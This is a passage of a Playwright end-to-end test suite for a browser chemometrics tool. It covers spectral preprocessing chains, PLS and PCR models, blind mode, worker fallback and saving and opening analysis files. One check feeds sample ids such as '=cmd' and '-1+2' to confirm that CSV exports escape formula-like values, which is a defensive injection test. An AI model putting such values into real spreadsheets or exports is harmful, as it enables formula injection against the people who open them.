      ["calibration", "1", "new", "", "calibration", "new"],
      true,
      true,
    ],
  );
  await dg.locator("#diagnostics-restore").tap();
  await ready();
  check("diagnostics: Restore in the card restores C7 through the page (two log entries)", [(await dg.evaluate(() => globalThis.patworksPage.numbers())).excludedIds, (await dg.evaluate(() => globalThis.patworksPage.logLines("curation"))).length, (await card()).limits.numTraining], [[], 2, 40]);
  // The page's own Exclude, double-tapped: one entry, with the reason typed for that sample, and its field cleared.
  await dg.locator('#table-diagnostics tr[data-id="C21"] td').nth(2).tap();
  await dg.locator("#exclude-reason").fill("typed for C21");
  await dg.evaluate(() => {
    const button = document.getElementById("exclude-sample");
    button.click();
    button.click();
  });
  await idle(dg);
  await ready();
  const pageLines = await dg.evaluate(() => globalThis.patworksPage.logLines("curation"));
  check(
    "diagnostics: a double tap on the page's Exclude from calibration logs C21 once, with its own reason, and clears that field",
    [pageLines.length, /^C21 excluded \(“typed for C21”\)/.test(pageLines.at(-1)), await dg.inputValue("#exclude-reason")],
    [3, true, ""],
  );
  await dg.locator("#diagnostics-restore").tap();
  await idle(dg);
  await ready();
  check("diagnostics: …and Restore in the card brings it back (four entries)", [(await dg.evaluate(() => globalThis.patworksPage.numbers())).excludedIds, (await dg.evaluate(() => globalThis.patworksPage.logLines("curation"))).length], [[], 4]);
  // While an exclusion is being recorded (the log's lock held back 1.5 s), a second tap is refused with a word, and a reason typed
  // meanwhile for another selected sample is kept: the first exclusion clears nothing and says nothing once it is done.
  await dg.locator('#table-diagnostics tr[data-id="C1"] td').nth(2).tap();
  const slowWrite = (setup) =>
    dg.evaluate(async (setup) => {
      const request = navigator.locks.request.bind(navigator.locks);
      navigator.locks.request = (...args) => new Promise((resolve) => setTimeout(resolve, 1500)).then(() => request(...args));
      const pause = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
      const type = (id, text) => {
        const field = document.getElementById(id);
        field.value = text;
        field.dispatchEvent(new Event("input", { bubbles: true }));
      };
      const row = (id) => document.querySelector(`#table-diagnostics tr[data-id="${id}"] td:nth-child(3)`);
      try {
        type(setup.field, `reason for ${setup.first}`);
        document.getElementById(setup.button).click();
        await pause(50);
        document.getElementById(setup.button).click();
        await pause(50);
        const second = (setup.button === "diagnostics-exclude" ? document.getElementById("diagnostics-action-status") : document.getElementById("curation-status")).textContent;
        row("C40").click();
        type(setup.field, "typed for C40 meanwhile");
        await pause(2500);
        while (document.body.dataset.busy) await pause(50);
        return { second, field: document.getElementById(setup.field).value, action: document.getElementById("diagnostics-action-status").textContent };
      } finally {
        navigator.locks.request = request;
      }
    }, setup);
  let raced = await slowWrite({ first: "C1", field: "diagnostics-reason", button: "diagnostics-exclude" });
  await idle(dg);
  await ready();
  let lines = await dg.evaluate(() => globalThis.patworksPage.logLines("curation"));
  check(
    "diagnostics: card, slow log write: the second tap says it is still recording C1; C40's reason survives C1's exclusion, which logs once with its own reason",
    [raced.second, raced.field, raced.action, await dg.evaluate(() => globalThis.patworksPage.state().selected), /^C1 excluded \(“reason for C1”\)/.test(lines.at(-1)), lines.length],
    ["Still recording C1's exclusion…", "typed for C40 meanwhile", "", { set: "cal", index: 39 }, true, 5],
  );
  await dg.locator('#table-diagnostics tr[data-id="C21"] td').nth(2).tap();
  raced = await slowWrite({ first: "C21", field: "exclude-reason", button: "exclude-sample" });
  await idle(dg);
  await ready();
  lines = await dg.evaluate(() => globalThis.patworksPage.logLines("curation"));
  check(
    "diagnostics: the page's own button, slow log write: the same (still recording C21; C40's reason kept; one entry)",
    [raced.second, raced.field, /^C21 excluded \(“reason for C21”\)/.test(lines.at(-1)), lines.length],
    ["Still recording C21's exclusion…", "typed for C40 meanwhile", true, 6],
  );
  for (const id of ["C1", "C21"]) {
    await dg.locator(`#table-diagnostics tr[data-id="${id}"] td`).nth(2).tap();
    await dg.locator("#diagnostics-restore").tap();
    await idle(dg);
    await ready();
  }
  check("diagnostics: …both restored (eight entries)", [(await dg.evaluate(() => globalThis.patworksPage.numbers())).excludedIds, (await dg.evaluate(() => globalThis.patworksPage.logLines("curation"))).length], [[], 8]);
  // Overtaken requests in a slow worker (a hook of the card for this check): the worker is restarted, and only the last answer is drawn.
  const drawnBefore = (await card()).drawnSeqs.length;
  await dg.evaluate(() => (globalThis.__patworksTestOnlyDiagnosticsDelayMs = 2500));
  await dg.selectOption("#lv", "3");
  await dg.selectOption("#lv", "6");
  await dg.selectOption("#lv", "5");
  await ready();
  d = await card();
  check(
    "diagnostics: with a slow worker, three LV changes restart it and draw only the last model's answer (5 LV)",
    [d.fresh, d.limits.components, d.restarts >= 1, d.drawnSeqs.slice(drawnBefore), d.where],
    [true, 5, true, [d.requests], "worker"],
  );
  // A study switch while the worker computes: the old study's numbers are cleared at once and never drawn.
  await dg.evaluate(() => (globalThis.__patworksTestOnlyDiagnosticsDelayMs = 6000));
  await dg.selectOption("#lv", "4");
  const switchSeqs = (await card()).drawnSeqs.length;
  {
    const [example] = await Promise.all([dg.waitForEvent("download"), dg.locator("#script-example").tap()]);
    const rows = (await readFile(await example.path(), "utf8")).trim().split("\n").map((line) => line.split(","));
    rows.slice(1).forEach((cells, i) => (cells[0] = `S${i + 1}`));
    await dg.setInputFiles("#spectra-open", { name: "renamed.csv", mimeType: "text/csv", buffer: Buffer.from(rows.map((cells) => cells.join(",")).join("\n")) });
    await dg.waitForFunction(() => /^Opened renamed\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
    await idle(dg);
    const during = await card();
    check("diagnostics: right after switching studies mid-computation, nothing of beer is plotted or listed", [during.plotted.length, during.tableOrder.length, during.fresh], [0, 0, false]);
    await ready();
    d = await card();
    check(
      "diagnostics: …then the new study's numbers alone are drawn (the beer request's answer was dropped)",
      [d.fresh, d.rows[0].id, d.drawnSeqs.length - switchSeqs, d.drawnSeqs.at(-1) === d.requests],
      [true, "S1", 1, true],
    );
    await dg.evaluate(() => (globalThis.__patworksTestOnlyDiagnosticsDelayMs = 0));
    await dg.locator("#study-beer").tap();
    await idle(dg);
    await dg.selectOption("#lv", "4");
    await ready();
  }
  // Quick changes: only the last model's diagnostics are drawn.
  await dg.evaluate(() => {
    const lv = document.getElementById("lv");
    for (const value of ["2", "6", "3", "5"]) {
      lv.value = value;
      lv.dispatchEvent(new Event("change", { bubbles: true }));
    }
  });
  await idle(dg);
  await ready();
  d = await card();
  check("diagnostics: after four quick LV changes the card shows the last one (5 LV), fresh", [d.fresh, d.limits.components, await dg.textContent("#tile-lv")], [true, 5, "5"]);
  await dg.selectOption("#lv", "4");
  await ready();
  // Blind mode: the test references never reach the computation, and nothing is shown or exported.
  const blindBefore = (await dg.evaluate(() => globalThis.patworksPage.logLines("blind"))).length;
  await dg.locator("#blind").check();
  await ready();
  d = await card();
  const testRows = d.rows.filter((r) => r.role === "test");
  check(
    "diagnostics: blind, the test references are withheld from the computation (20 blanked) and the test residuals and triage hidden in the card",
    [d.fresh, d.blanked, testRows.length, testRows.every((r) => r.studentizedResidual === null && r.archetype === null && !r.flags.includes("|r| > 2"))],
    [true, 20, 20, true],
  );
  check(
    "diagnostics: blind, the study posted to the worker has no finite test reference, and the worker's answer no finite test residual",
    [await lastStudyPosted(), d.rawFiniteTestResiduals],
    [{ test: 20, finiteTest: 0 }, 0],
  );
  check(
    "diagnostics: …the table says hidden, and leverage, T², Q, DModX of the test beers (no reference needed) stay",
    [await dg.locator('#table-diagnostics tr[data-id="T6"] td').nth(3).textContent(), await dg.locator('#table-diagnostics tr[data-id="T6"] td').nth(9).textContent(), Number.isFinite(testRows[5].leverage) && Number.isFinite(testRows[5].t2)],
    ["hidden", "hidden", true],
  );
  cmp = versusApi(d, await api([], true));
  check(`diagnostics: blind, the calibration numbers still equal the API's (largest relative difference ${cmp.worst.toExponential(1)})`, [cmp.same, cmp.worst <= 1e-12], [true, true]);
  const [blindFile] = await Promise.all([dg.waitForEvent("download"), dg.locator("#diagnostics-download").tap()]);
  const blindSheet = parseCsv(await readFile(await blindFile.path(), "utf8"));
  check(
    "diagnostics: the blind export leaves the test studentized residuals, flags and triage empty and is named -blind",
    [/-blind-/.test(blindFile.suggestedFilename()), blindSheet.records.filter((r) => r.role === "test").every((r) => r.studentized_residual === "" && r.studentized_beyond === "" && r.triage === "" && r.leverage !== ""), blindSheet.records.filter((r) => r.role === "calibration").every((r) => r.studentized_residual !== "")],
    [true, true, true],
  );
  check("diagnostics: opening the card and exporting while blind logs nothing", (await dg.evaluate(() => globalThis.patworksPage.logLines("blind"))).length, blindBefore);
  await dg.locator("#reveal").tap();
  await ready();
  d = await card();
  check(
    "diagnostics: Lock and show test results brings the test residuals back, computed with the references (sent again)",
    [d.blanked, d.rows.find((r) => r.id === "T6").studentizedResidual.toFixed(2), await lastStudyPosted(), d.rawFiniteTestResiduals],
    [0, "5.43", { test: 20, finiteTest: 20 }, 20],
  );
  check("diagnostics: the blind-mode log has the lock entry only (the card adds none)", (await dg.evaluate(() => globalThis.patworksPage.logLines("blind"))).length, blindBefore + 1);
  // From the export list too.
  await dg.locator("#export-panel summary").tap();
  const [listed] = await Promise.all([dg.waitForEvent("download"), dg.locator("#export-sample-diagnostics").tap()]);
  check("diagnostics: Export lists Sample diagnostics", /-sample-diagnostics\.csv$/.test(listed.suggestedFilename()), true);
  // Another study: ids that look like formulas are escaped as in every export, and the card follows the study.
  const [example] = await Promise.all([dg.waitForEvent("download"), dg.locator("#script-example").tap()]);
  const odd = (await readFile(await example.path(), "utf8")).trim().split("\n").map((line) => line.split(","));
  odd[1][0] = "=cmd";
  odd[2][0] = "-1+2";
  odd[3][0] = "-3";
  await dg.setInputFiles("#spectra-open", { name: "odd-ids.csv", mimeType: "text/csv", buffer: Buffer.from(odd.map((cells) => cells.join(",")).join("\n")) });
  await dg.waitForFunction(() => /^Opened odd-ids\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(dg);
  await ready();
  d = await card();
  check("diagnostics: opening another study, the card shows its samples", [d.fresh, d.rows.slice(0, 3).map((r) => r.id)], [true, ["=cmd", "-1+2", "-3"]]);
  const [oddFile] = await Promise.all([dg.waitForEvent("download"), dg.locator("#diagnostics-download").tap()]);
  check("diagnostics: its export escapes formula-like ids (=cmd, -1+2) and keeps signed numbers (-3)", parseCsv(await readFile(await oddFile.path(), "utf8")).records.slice(0, 3).map((r) => r.id), ["'=cmd", "'-1+2", "-3"]);
  // Without a worker (it cannot start), the same numbers are computed on the page.
  // (A context of its own without the offline copy, which would answer for the worker's file.)
  const noWorkerContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" });
  const noWorker = await noWorkerContext.newPage();
  noWorker.on("pageerror", (error) => errors.push(`diagnostics, no worker: ${error.message}`));
  await noWorker.route("**/diagnostics-worker.js", (route) => route.fulfill({ status: 404, body: "" }));
  await noWorker.goto(`${origin}/?lv=4`);
  await noWorker.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–" && globalThis.patworksPage.diagnostics());
  await noWorker.locator("#diagnostics-panel summary").tap();
  await noWorker.waitForFunction(() => globalThis.patworksPage.diagnostics().fresh, null, { timeout: 30000 });
  const onPage = await noWorker.evaluate(() => globalThis.patworksPage.diagnostics());
  check("diagnostics: when its worker cannot start, the card computes on the page", [onPage.where, onPage.plotted.length, onPage.rows.find((r) => r.id === "T6").studentizedResidual.toFixed(2)], ["page", 40, "5.43"]);
  // On the page a running computation cannot be stopped: overtaken, the newest request waits for it (never two at once).
  const pageDrawn = onPage.drawnSeqs.length;
  await noWorker.evaluate(() => (globalThis.__patworksTestOnlyDiagnosticsDelayMs = 2500));
  for (const lv of ["3", "6", "5"]) await noWorker.selectOption("#lv", lv);
  await noWorker.waitForFunction(() => globalThis.patworksPage.diagnostics().fresh && !document.body.dataset.diagnosticsBusy, null, { timeout: 30000 });
  const slowPage = await noWorker.evaluate(() => globalThis.patworksPage.diagnostics());
  check(
    "diagnostics: on the page, three quick LV changes run one computation at a time and draw only the last (5 LV)",
    [slowPage.limits.components, slowPage.mostOnPage, slowPage.drawnSeqs.slice(pageDrawn), slowPage.restarts],
    [5, 1, [slowPage.requests], 0],
  );
  // A worker that starts but cannot load the engine says so, and the card computes on the page.
  const failing = await noWorkerContext.newPage();
  failing.on("pageerror", (error) => errors.push(`diagnostics, failing worker: ${error.message}`));
  await failing.route("**/diagnostics-worker.js", (route) =>
    route.fulfill({ status: 200, contentType: "text/javascript", body: 'self.postMessage({ type: "load-failed", message: "no engine here (a check)" });' }),
  );
  await failing.goto(`${origin}/?lv=4`);
  await failing.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–" && globalThis.patworksPage.diagnostics());
  await failing.locator("#diagnostics-panel summary").tap();
  await failing.waitForFunction(() => globalThis.patworksPage.diagnostics().fresh, null, { timeout: 30000 });
  const fellBack = await failing.evaluate(() => globalThis.patworksPage.diagnostics());
  check("diagnostics: a worker that reports it could not load the engine is given up, and the card computes on the page", [fellBack.where, fellBack.plotted.length], ["page", 40]);
  await noWorkerContext.close();
  }
  await dgContext.close();
}

// A file that fails to load must not leave a page stuck at "Starting".
const broken = await browser.newPage();
await broken.route("**/pkg/patworks_wasm.js", (route) => route.fulfill({ status: 404, body: "" }));
await broken.goto(origin);
await broken.waitForSelector("#error:not([hidden])", { timeout: 25000 });
check("a missing module shows a diagnostic", /could not start/.test(await broken.textContent("#error")), true);
await broken.close();

// ---------------------------------------------------------------- preprocessing card and model choice
// The Preprocessing card (baseline, scatter, smoothing/derivative, scaling)
// and PLS or PCR: each control changes the token, the numbers agree with
// patworks.js, blind mode logs the model with its chain and model, and
// Save / Open round-trips both (version 3 when a page without them could
// not fit the file).
{
  const prepContext = await browser.newContext({ ...devices["iPad (gen 7)"] });
  const prep = await prepContext.newPage();
  prep.on("pageerror", (error) => errors.push(`prep: ${error.message}`));
  prep.on("console", (message) => message.type() === "error" && errors.push(`prep: ${message.text()}`));
  const ready = async (url) => {
    await prep.goto(url);
    await prep.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
    await idle(prep);
  };
  const token = () => prep.evaluate(() => globalThis.patworksPage.state().preprocess);
  const optionsShown = () => prep.evaluate(() => [...document.querySelectorAll("#prep-card .inline-field")].filter((field) => !field.hidden).map((field) => field.querySelector("select, input").id));
  const prepTiles = () => prep.evaluate(() => ["tile-lv", "tile-rmsecv", "tile-rmsep"].map((id) => document.getElementById(id).textContent));
  const runHere = async () => {
    if (!(await prep.evaluate(() => document.getElementById("code-panel").open))) await prep.locator("#code-panel summary").tap();
    await prep.locator("#code-run").tap();
    await prep.waitForFunction(() => /results|failed/.test(document.getElementById("code-status").textContent));
    return prep.textContent("#code-status");
  };
  const saveFile = async () => {
    const [file] = await Promise.all([prep.waitForEvent("download"), prep.locator("#analysis-save").tap()]);
    return JSON.parse(await readFile(await file.path(), "utf8"));
  };

  await ready(`${origin}/?lv=4`);
  check(
    "prep: the default is SNV only and PLS, as Appendix A2 (4 LV: RMSECV 1.186, RMSEP 0.792)",
    [await token(), await prep.inputValue("#model"), await optionsShown(), await prepTiles()],
    ["snv", "pls", [], ["4", "1.186", "0.792"]],
  );
  check("prep: the summary says what happens, in order, and that SNV refuses flat spectra", await prep.textContent("#prep-summary"), "SNV, then mean-centring, then PLS. SNV refuses flat spectra.");
  const defaultFile = await saveFile();
  check("prep: a file of the default model is version 1 and names PLS", [defaultFile.version, defaultFile.settings.model, defaultFile.settings.preprocess], [1, "pls", "snv"]);

  // Every slot, with its options shown only when they apply.
  const steps = [
    ["#pre-baseline", "asls", "asls(1e5,0.01)>snv", ["pre-lambda", "pre-asls-p"]],
    ["#pre-lambda", "7", "asls(1e7,0.01)>snv", ["pre-lambda", "pre-asls-p"]],
    ["#pre-asls-p", "0.05", "asls(1e7,0.05)>snv", ["pre-lambda", "pre-asls-p"]],
    ["#pre-baseline", "airpls", "airpls(1e7)>snv", ["pre-lambda"]],
    ["#pre-baseline", "detrend", "detrend(2)>snv", ["pre-detrend-order"]],
    ["#pre-detrend-order", "1", "detrend(1)>snv", ["pre-detrend-order"]],
    ["#pre-baseline", "rubberband", "rubberband>snv", []],
    ["#pre-baseline", "arpls", "arpls(1e7)>snv", ["pre-lambda"]],
    ["#pre-scatter", "rnv", "arpls(1e7)>rnv(25)", ["pre-lambda", "pre-rnv-percentile"]],
    ["#pre-scatter", "emsc", "arpls(1e7)>emsc(2)", ["pre-lambda", "pre-emsc-order"]],
    ["#pre-filter", "nw1", "arpls(1e7)>emsc(2)>nw(5,3,1)", ["pre-lambda", "pre-emsc-order", "pre-nw-segment", "pre-nw-gap"]],
    ["#pre-nw-gap", "7", "arpls(1e7)>emsc(2)>nw(5,7,1)", ["pre-lambda", "pre-emsc-order", "pre-nw-segment", "pre-nw-gap"]],
    ["#pre-filter", "nw2", "arpls(1e7)>emsc(2)>nw(5,7,2)", ["pre-lambda", "pre-emsc-order", "pre-nw-segment", "pre-nw-gap"]],
    ["#pre-filter", "sg1", "arpls(1e7)>emsc(2)>sg(15,2,1)", ["pre-lambda", "pre-emsc-order", "sg-window", "pre-sg-order"]],
    ["#pre-filter", "sg0", "arpls(1e7)>emsc(2)>sg(15,2,0)", ["pre-lambda", "pre-emsc-order", "sg-window", "pre-sg-order"]],
    ["#pre-sg-order", "3", "arpls(1e7)>emsc(2)>sg(15,3,0)", ["pre-lambda", "pre-emsc-order", "sg-window", "pre-sg-order"]],
    ["#pre-scaling", "pareto", "arpls(1e7)>emsc(2)>sg(15,3,0)>pareto", ["pre-lambda", "pre-emsc-order", "sg-window", "pre-sg-order"]],
  ];
  const stepResults = [];
  for (const [select, value, wanted, shown] of steps) {
    await prep.selectOption(select, value);
    const [got, options] = [await token(), await optionsShown()];
    if (got !== wanted || JSON.stringify(options) !== JSON.stringify(shown)) stepResults.push(`${select}=${value}: ${got} ${JSON.stringify(options)}`);
  }
  check(`prep: ${steps.length} choices on the card each give their token and show only their options`, stepResults, []);
  check(
    "prep: every control of the card is at least 44 px tall on an iPad, with a label",
    await prep.evaluate(() =>
      [...document.querySelectorAll("#prep-card select, #prep-card input, #model, #lv")]
        .filter((control) => control.offsetParent !== null)
        .filter((control) => control.getBoundingClientRect().height < 44 || !(control.labels?.length || control.getAttribute("aria-label")))
        .map((control) => control.id),
    ),
    [],
  );
  check(
    "prep: the card fits the iPad width (no sideways scrolling)",
    await prep.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth),
    true,
  );
  check(
    "prep: the summary names the chain and what is learned per fold",
    await prep.textContent("#prep-summary"),
    "ArPLS baseline (λ 10⁷), then EMSC (order 2), then Savitzky–Golay smoothing (15 points, order 3), then Pareto scaling, then PLS. EMSC and the scaling are refitted in each CV fold. EMSC refuses flat spectra.",
  );
  await prep.locator("#code-panel summary").tap();
  check(
    "prep: the code writes the chain with patworks.js",
    /pw\.pipeline\(pw\.arpls\(\{ lambda: 1e7 \}\), pw\.emsc\(\{ order: 2 \}\), pw\.savgol\(\{ window: 15, polyOrder: 3, derivative: 0 \}\), pw\.paretoScale\(\), pw\.pls\(\{ components: 4, scale: false \}\)\)/.test(await prep.textContent("#code")),
    true,
  );
  check("prep: Run it here agrees with the page for that chain (PLS)", /^Same results/.test(await runHere()), true);
  const recipePls = JSON.parse(await prep.textContent("#recipe"));
  check("prep: the recipe lists the resolved steps in order", JSON.stringify(recipePls).includes('"ArPLS"') && JSON.stringify(recipePls).includes('"ParetoScaler"'), true);

  // PCR: labels, numbers, no VIP.
  await prep.selectOption("#model", "pcr");
  const pcrNumbers = await prep.evaluate(() => globalThis.patworksPage.numbers());
  check(
    "prep: PCR names principal components everywhere",
    await prep.evaluate(() => [
      document.getElementById("tile-lv-label").textContent,
      document.getElementById("lv").getAttribute("aria-label"),
      document.getElementById("rmse-title").textContent,
      document.querySelector("#table-lv th").textContent,
      /^\d+-PC PCR model \(read as the PCA of the spectra it regresses on\)/.test(document.getElementById("outliers-hint").textContent.replace(/^The /, "")),
      /VIP is a PLS measure/.test(document.getElementById("coef-hint").textContent),
      /, then PCR\./.test(document.getElementById("prep-summary").textContent),
    ]),
    ["Principal components", "Number of principal components", "Choosing the principal components", "Principal components", true, true, true],
  );
  check("prep: the code fits PCR", /pw\.pcr\(\{ components: \d+, scale: false, fitIntercept: true \}\)/.test(await prep.textContent("#code")), true);
  check("prep: Run it here agrees with the page for that chain (PCR)", /^Same results/.test(await runHere()), true);
  // The same numbers computed independently in the page through patworks.js.
  const apiGap = await prep.evaluate(async (lv) => {
    const pw = await import("./patworks.js");
    await pw.load();
    const beer = await pw.datasets.load("beer");
    const template = pw.pipeline(pw.arpls({ lambda: 1e7 }), pw.emsc({ order: 2 }), pw.savgol({ window: 15, polyOrder: 3, derivative: 0 }), pw.paretoScale(), pw.pcr({ components: lv }));
    const cv = await pw.crossValidate(template, beer.role("calibration"), { method: "venetian", folds: 5 });
    const fitted = await template.fit(beer.role("calibration"));
    const test = (await fitted.predict(beer.role("test"))).values;
    fitted.dispose();
    const page = globalThis.patworksPage.numbers();
    let worst = Math.abs(cv.rmse - page.rmsecv);
    cv.predictions.values.forEach((v, i) => (worst = Math.max(worst, Math.abs(v - page.outOfFold[i]))));
    test.forEach((v, i) => (worst = Math.max(worst, Math.abs(v - page.testPredictions[i]))));
    return worst;
  }, pcrNumbers.lv);
  check("prep: PCR's cross-validation and test predictions equal pw.crossValidate and a fitted pw.pcr pipeline (≤ 1e-9)", apiGap <= 1e-9, true);
  const pcrDetails = await prep.evaluate(() => globalThis.patworksPage.details());
  await prep.locator("#export-panel summary").tap();
  const [coefDownload] = await Promise.all([prep.waitForEvent("download"), prep.locator('button[data-export="coefficients"]').tap()]);
  const coefRows = parseCsv(await readFile(await coefDownload.path(), "utf8"));
  check(
    "prep: PCR has no VIP: the coefficients file keeps its columns, VIP cells empty",
    [pcrDetails.vip, coefRows.header.join(","), coefRows.records.every((r) => r.vip === "" && r.vip_above_1 === "" && r.coefficient !== ""), /-pcr-\d+pc-/.test(coefDownload.suggestedFilename())],
    [null, "wavelength_nm,source_column,coefficient,vip,vip_above_1,intercept", true, true],
  );
  // As modelled: the spectra drawn are the chain's output, the model's own input
  // (test rows · coefficients + intercept = the test predictions).
  await prep.locator('label[for="view-model"]').tap();
  const modelled = await prep.evaluate(() => globalThis.patworksPage.spectra());
  let asModelledGap = 0;
  pcrNumbers.testPredictions.forEach((value, i) => {
    let sum = modelled.intercept;
    for (let j = 0; j < modelled.cols; j++) sum += modelled.test[i * modelled.cols + j] * modelled.coef[j];
    asModelledGap = Math.max(asModelledGap, Math.abs(sum - value));
  });
  check("prep: As modelled draws the output of the whole chain (its test rows give the test predictions, ≤ 1e-9)", [modelled.view, modelled.cols, asModelledGap <= 1e-9], ["model", 926, true]);
  await prep.locator('label[for="view-raw"]').tap();

  // Save and open: version 3, every setting back, every prediction the same.
  const pcrFile = await saveFile();
  check(
    "prep: a PCR file is version 3 with its model and chain",
    [pcrFile.version, pcrFile.settings.model, pcrFile.settings.preprocess],
    [3, "pcr", "arpls(1e7)>emsc(2)>sg(15,3,0)>pareto"],
  );
  const reader = await (await browser.newContext({ ...devices["iPad (gen 7)"] })).newPage();
  reader.on("pageerror", (error) => errors.push(`prep reader: ${error.message}`));
  await reader.goto(`${origin}/?lv=7`);
  await reader.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
  const openIn = async (target, name, json) => {
    await target.setInputFiles("#analysis-open", { name, mimeType: "application/json", buffer: Buffer.from(JSON.stringify(json)) });
    await target.waitForFunction((n) => document.getElementById("file-status").textContent.includes(n), name);
    await idle(target);
    return target.textContent("#file-status");
  };
  const opened = await openIn(reader, "pcr-chain.json", pcrFile);
  check(
    "prep: opening it restores PCR and the chain, and every prediction matches",
    [/all 60 saved predictions match/.test(opened), await reader.evaluate(() => [globalThis.patworksPage.state().model, globalThis.patworksPage.state().preprocess]), await reader.inputValue("#pre-baseline"), await reader.inputValue("#model")],
    [true, ["pcr", "arpls(1e7)>emsc(2)>sg(15,3,0)>pareto"], "arpls", "pcr"],
  );
  const v1 = structuredClone(defaultFile);
  delete v1.settings.model;
  const openedV1 = await openIn(reader, "before-model-choice.json", v1);
  check(
    "prep: a file without a model (as every file before the model choice) opens as PLS, its predictions matching",
    [/all 60 saved predictions match/.test(openedV1), await reader.evaluate(() => [globalThis.patworksPage.state().model, globalThis.patworksPage.state().preprocess])],
    [true, ["pls", "snv"]],
  );
  const badModel = await openIn(reader, "bad-model.json", { ...pcrFile, settings: { ...pcrFile.settings, model: "mlr" } });
  check("prep: an unknown model in a file is ignored as invalid and named", /Ignored as invalid: model/.test(badModel), true);
  // (Version 4 is the card's later steps, a split chosen in the page or PLS-DA; the first version this page does not read is 5.)
  const future = await openIn(reader, "version-5.json", { ...pcrFile, version: 5 });
  check("prep: a file of a later version is refused, and the page says how to open it", future, "version-5.json was saved by a newer version of this page (format 5). Open it with the page online, so that it updates; nothing changed.");
  await reader.context().close();

  // The address.
  await ready(`${origin}/?model=pcr&pre=${encodeURIComponent("asls(1e6,0.02)>msc>autoscale")}&lv=3`);
  check(
    "prep: a link opens PCR with its chain",
    [await token(), await prep.inputValue("#model"), await prep.inputValue("#pre-lambda"), await prep.inputValue("#pre-asls-p"), await prep.inputValue("#pre-scaling"), (await prepTiles())[0]],
    ["asls(1e6,0.02)>msc>autoscale", "pcr", "6", "0.02", "autoscale", "3"],
  );
  await ready(`${origin}/?model=mlr&pre=${encodeURIComponent("asls(1e6,0.03)")}`);
  check("prep: a link with an unknown model or option is ignored (PLS, SNV)", [await prep.evaluate(() => globalThis.patworksPage.state().model), await token()], ["pls", "snv"]);

  // Blind mode: test results stay hidden; the log names the chain and the model.
  await ready(`${origin}/?blind=1&model=pcr&pre=${encodeURIComponent("msc>autoscale")}&lv=3`);
  check("prep blind: PCR with a chain keeps the test results hidden", (await prepTiles())[2], "hidden");
  await prep.locator("#reveal").tap();
  await prep.selectOption("#pre-scaling", "none");
  await prep.selectOption("#model", "pls");
  const entries = await prep.evaluate(() => globalThis.patworksPage.state().exposures.filter((entry) => !entry.imported).map((entry) => [entry.how, entry.model, entry.key]));
  check(
    "prep blind: the lock and each later model are logged with their chain and model; PCR keys end in m:pcr, a PLS key is exactly the key PLS always had",
    entries,
    [
      ["locked", "MSC, autoscaled, 400–2250 nm, PCR with 3 principal components, venetian blinds (5 folds)", "msc>autoscale|400|2250|venetian|5||3|m:pcr"],
      ["seen after locking", "MSC, 400–2250 nm, PCR with 3 principal components, venetian blinds (5 folds)", "msc|400|2250|venetian|5||3|m:pcr"],
      ["seen after locking", "MSC, 400–2250 nm, 3 LV, venetian blinds (5 folds)", "msc|400|2250|venetian|5||3"],
    ],
  );
  // Tokens are kept canonical: a link with leading zeros opens the canonical
  // token (same model, one key), and a key an earlier page logged under the
  // other spelling names the same model.
  await ready(`${origin}/?lv=4&pre=${encodeURIComponent("snv>sg(015,02,1)")}`);
  check("prep: a link with sg(015,02,1) opens and is kept as sg(15,2,1)", [await token(), await prep.inputValue("#sg-window")], ["snv>sg(15,2,1)", "15"]);
  await ready(`${origin}/?lv=4&pre=${encodeURIComponent(`sg(${"0".repeat(100)}15,2,1)`)}`);
  check("prep: a token over 100 characters is refused (the page starts with SNV)", await token(), "snv");
  check(
    "prep: a blind-mode key logged under sg(015,2,1) names the same model as sg(15,2,1); other models differ",
    await prep.evaluate(() => {
      const same = globalThis.patworksPage.sameModelKey;
      return [same("sg(015,2,1)|400|2250|venetian|5||4", "sg(15,2,1)|400|2250|venetian|5||4"), same("snv>sg(15,02,1)|400|2250|venetian|5||4", "snv>sg(15,2,1)|400|2250|venetian|5||4"), same("sg(015,2,1)|400|2250|venetian|5||4", "sg(15,2,1)|400|2250|venetian|5||5"), same("sg(15,2,1)|400|2250|venetian|5||4", "sg(15,2,1)|400|2250|venetian|5||4|m:pcr")];
    }),
    [true, true, false, false],
  );
  await prepContext.close();
}
// Saved files: a PLS chain beyond the first grammar and a curated PCR are
// version 3; a non-canonical token from an earlier page opens canonical,
// every prediction matching.
{
  const vContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const v = await vContext.newPage();
  v.on("pageerror", (error) => errors.push(`prep versions: ${error.message}`));
  const at = async (url) => {
    await v.goto(url);
    await v.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
    await idle(v);
  };
  const saveV = async () => {
    const [file] = await Promise.all([v.waitForEvent("download"), v.locator("#analysis-save").tap()]);
    return JSON.parse(await readFile(await file.path(), "utf8"));
  };
  await at(`${origin}/?lv=4&pre=${encodeURIComponent("asls(1e5,0.01)>snv")}`);
  const plsNew = await saveV();
  await at(`${origin}/?lv=4&pre=snv`);
  const plsOld = await saveV();
  await v.locator("#curation-form-panel summary").tap();
  await v.selectOption("#exclude-id", "C3");
  await v.locator("#exclude-id-button").tap();
  await v.selectOption("#model", "pcr");
  const pcrCurated = await saveV();
  check(
    "prep versions: a PLS file with a new-only step and a curated PCR file are version 3; SNV PLS stays version 1",
    [[plsNew.version, plsNew.settings.model, plsNew.settings.preprocess], [pcrCurated.version, pcrCurated.settings.model, pcrCurated.settings.excluded.map((e) => e.id)], plsOld.version],
    [[3, "pls", "asls(1e5,0.01)>snv"], [3, "pcr", ["C3"]], 1],
  );
  // An earlier page saved the token as typed in its link: snv>sg(015,02,1).
  await at(`${origin}/?lv=4&pre=${encodeURIComponent("snv>sg(15,2,1)")}`);
  const canonicalFile = await saveV();
  const earlier = { ...canonicalFile, settings: { ...canonicalFile.settings, preprocess: "snv>sg(015,02,1)" } };
  await at(`${origin}/?lv=7`);
  await v.setInputFiles("#analysis-open", { name: "earlier.json", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(earlier)) });
